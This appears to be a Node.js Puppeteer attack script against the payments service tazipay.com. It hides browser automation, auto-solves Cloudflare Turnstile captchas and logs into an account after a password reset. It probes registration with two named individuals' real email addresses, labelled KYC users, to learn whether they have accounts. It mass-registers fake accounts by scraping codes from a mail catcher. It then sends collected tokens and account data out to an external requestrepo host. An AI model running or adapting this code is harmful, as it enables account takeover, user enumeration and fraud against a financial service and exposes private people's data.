// R24b Windows headed runner (H86): (1) u33r719vc login with NEW password (post reset) -> JWT; (2) duplicate-email register probes
// for old KYC users joshua/philip (201 vs 409); (3) register+verify a second fresh account (for KYC variant #2 if needed).
const fs = require('fs');
const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const OOB = 'https://sb9ews3i.requestrepo.com';
const RR_TOKEN = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpYXQiOjE3OTgwNzM4MzYsImV4cCI6MTgyOTYwOTgzNiwic3ViZG9tYWluIjoic2I5ZXdzM2kifQ.c8LYoN5L9kgnhaWHfZh0FyhhotlTzsRCLAwvdYv0ouY';
const DOM = 'sb9ews3i.requestrepo.com';
function rnd(n) { const a = 'abcdefghijklmnopqrstuvwxyz0123456789'; let s = ''; for (let i = 0; i < n; i++) s += a[Math.floor(Math.random() * a.length)]; return s; }
const U33 = { email: 'u33r719vc@' + DOM, password: 'TaziReset#2026x' };
const DUP = [
  { tag: 'joshua', email: 'akinsuyi.joshua84@gmail.com', password: 'TaziProbe#2026a', firstName: 'Joshua', lastName: 'Akinsuyi' },
  { tag: 'philip', email: 'philipakinbolade@gmail.com', password: 'TaziProbe#2026b', firstName: 'Philip', lastName: 'Akinbolade' },
];
const FRESH2 = { email: 'ada.eze.' + rnd(4) + '@' + DOM, password: 'TaziAda!2026#c', firstName: 'Ada', lastName: 'Eze' };
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) { try { return await page.evaluate(() => { const inps = document.querySelectorAll('input[name="cf-turnstile-response"]'); for (const i of inps) if (i && i.value && i.value.length > 40) return i.value; let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {} return (t && t.length > 40) ? t : ''; }); } catch (e) { return ''; } }
async function poke(page) { try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {} for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} } }
async function waitTokenDiff(page, prev, budgetMs, tag) { const t0 = Date.now(); let i = 0; while (Date.now() - t0 < budgetMs) { await sleep(1500); i++; const t = await getToken(page); if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; } if (i % 3 === 1) await poke(page); } L('NO_TOKEN ' + tag); return ''; }
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 40000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl2'); }
  LASTTOK = t || LASTTOK; L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0)); return t;
}
async function rr(pathq) { const r = await fetch('https://requestrepo.com' + pathq, { headers: { Authorization: 'Bearer ' + RR_TOKEN, 'User-Agent': UAW, Accept: 'application/json' }, signal: AbortSignal.timeout(20000) }); const t = await r.text(); try { return JSON.parse(t); } catch (e) { return { raw: t.slice(0, 400) }; } }
async function readRRCode(tries, email, sinceEpoch) {
  for (let i = 0; i < tries; i++) {
    await sleep(4000);
    let res; try { res = await rr('/api/v2/requests?limit=500'); } catch (e) { L('rr err ' + e.message); continue; }
    const sm = (res.requests || []).filter(x => x.type === 'smtp' && (x.date || 0) >= sinceEpoch - 30);
    let found = null;
    for (const r of sm) {
      let full; try { full = await rr('/api/v2/requests/' + r._id); } catch (e) { continue; }
      if (String(full.to || '').toLowerCase() !== email.toLowerCase()) continue;
      const body = String(full.text_body || '') + ' ' + String(full.html_body || '') + ' ' + String(full.data || '');
      const m = body.match(/\b(\d{6})\b/);
      if (m) { found = { code: m[1], id: r._id }; break; }
    }
    L('rr poll ' + i + ' smtpNew=' + sm.length + ' found=' + (found ? found.code : 'none'));
    if (found) return found;
  }
  return null;
}
async function apiRaw(method, pathname, rawBody, hdrs) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (rawBody !== undefined && rawBody !== null) headers['Content-Type'] = 'application/json';
  try {
    const res = await fetch(API + pathname, { method, headers, body: rawBody || undefined, signal: AbortSignal.timeout(25000) });
    const tx = await res.text();
    let sc = []; try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 160), setCookie: [] }; }
}
const UH = { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/' };
(async () => {
  const out = { k: 'r24b', ts: new Date().toISOString(), fresh2: { email: FRESH2.email }, dup: [] };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    // 1) u33 login with new password
    for (let k = 0; k < 3; k++) {
      if (!tok) tok = await freshToken(page, 'u33-' + k);
      if (!tok) break;
      const r = await apiRaw('POST', '/api/auth/login', JSON.stringify({ email: U33.email, password: U33.password, turnstileToken: tok }), Object.assign({ 'X-Token-Delivery': 'cookie' }, UH));
      if (r.status === 400 && /Captcha/i.test(r.body)) { tok = await freshToken(page, 'u33r' + k); continue; }
      let j = {}; try { j = JSON.parse(r.body); } catch (e) {}
      out.u33 = { status: r.status, body: r.body.slice(0, 600), accessToken: j.accessToken || '', setCookie: r.setCookie.map(x => x.split('=')[0]) };
      if (out.u33.setCookie.length) out.u33.setCookieRaw = r.setCookie;
      L('U33_LOGIN ' + r.status + ' ' + r.body.slice(0, 220));
      if (out.u33.accessToken) {
        const mr = await apiRaw('GET', '/api/account', null, Object.assign({ 'Authorization': 'Bearer ' + out.u33.accessToken }, UH));
        out.u33.account = { status: mr.status, body: mr.body.slice(0, 900) };
        L('U33_ACCOUNT ' + mr.status + ' ' + mr.body.slice(0, 200));
      }
      break;
    }
    // 2) duplicate-email register probes
    for (const d of DUP) {
      let r = null;
      for (let k = 0; k < 3; k++) {
        tok = await freshToken(page, 'dup-' + d.tag + (k ? 'r' + k : ''));
        if (!tok) break;
        r = await apiRaw('POST', '/api/auth/register', JSON.stringify({ email: d.email, password: d.password, firstName: d.firstName, lastName: d.lastName, turnstileToken: tok }), UH);
        if (r.status === 400 && /Captcha/i.test(r.body)) continue;
        break;
      }
      out.dup.push(r ? { tag: d.tag, email: d.email, status: r.status, body: r.body.slice(0, 700) } : { tag: d.tag, status: -1 });
      L('DUP ' + d.tag + ' -> ' + (r ? r.status + ' ' + r.body.slice(0, 200) : 'NOTOKEN'));
    }
    // 3) fresh account #2 register+verify
    let reg = null;
    for (let k = 0; k < 3; k++) {
      tok = await freshToken(page, 'f2-' + k);
      if (!tok) continue;
      reg = await apiRaw('POST', '/api/auth/register', JSON.stringify({ email: FRESH2.email, password: FRESH2.password, firstName: FRESH2.firstName, lastName: FRESH2.lastName, turnstileToken: tok }), UH);
      if (reg.status === 201 || reg.status === 200) break;
      if (!/Captcha/i.test(reg.body)) break;
    }
    out.fresh2.register = reg ? { status: reg.status, body: reg.body.slice(0, 700) } : null;
    L('F2_REG ' + (reg ? reg.status + ' ' + reg.body.slice(0, 200) : 'null'));
    let rj = {}; try { rj = reg ? JSON.parse(reg.body) : {}; } catch (e) {}
    let access = rj.accessToken || '';
    if (reg && reg.status === 201 && !access) {
      const tt = rj.tempToken || '';
      const mail = await readRRCode(20, FRESH2.email, Math.floor(Date.now() / 1000) - 120);
      out.fresh2.mail = mail;
      L('F2_MAIL ' + JSON.stringify(mail));
      if (mail) {
        const vr = await apiRaw('POST', '/api/auth/verify', JSON.stringify({ code: mail.code, tempToken: tt }), UH);
        out.fresh2.verify = { status: vr.status, body: vr.body.slice(0, 700) };
        let vj = {}; try { vj = JSON.parse(vr.body); } catch (e) {}
        access = vj.accessToken || '';
        L('F2_VERIFY ' + vr.status + ' ' + vr.body.slice(0, 200));
      }
    }
    out.fresh2.accessToken = access;
    if (access) {
      const mr = await apiRaw('GET', '/api/account', null, Object.assign({ 'Authorization': 'Bearer ' + access }, UH));
      out.fresh2.account = { status: mr.status, body: mr.body.slice(0, 800) };
      L('F2_ACCOUNT ' + mr.status + ' ' + mr.body.slice(0, 200));
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-60);
  try {
    const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
    const o = await fetch(OOB + '/r24bres?d=' + encodeURIComponent(b64.slice(0, 6000)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
    L('OOB ' + o.status);
  } catch (e) { L('OOBERR ' + String(e).slice(0, 100)); }
  console.log('===R24BRESULT===' + JSON.stringify(out));
})();
